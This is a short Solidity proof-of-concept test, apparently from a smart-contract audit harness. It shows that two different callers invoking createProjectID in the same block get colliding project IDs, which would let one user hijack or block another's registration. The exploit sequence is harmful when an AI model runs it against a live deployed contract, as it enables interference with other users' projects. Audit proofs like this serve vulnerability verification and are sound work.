// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attackerA = address(0xA11CE1);
        address attackerB = address(0xA11CE2);

        // Same block: block.timestamp identical for both calls.
        vm.prank(attackerA);
        bytes32 idA = blueprint.createProjectID();

        vm.prank(attackerB);
        bytes32 idB = blueprint.createProjectID();

        // Claimed harm: same-block project IDs collide across users, letting one
        // user hijack/block another's project registration.
        assertEq(idA, idB, "project IDs did not collide across users");
    }
}
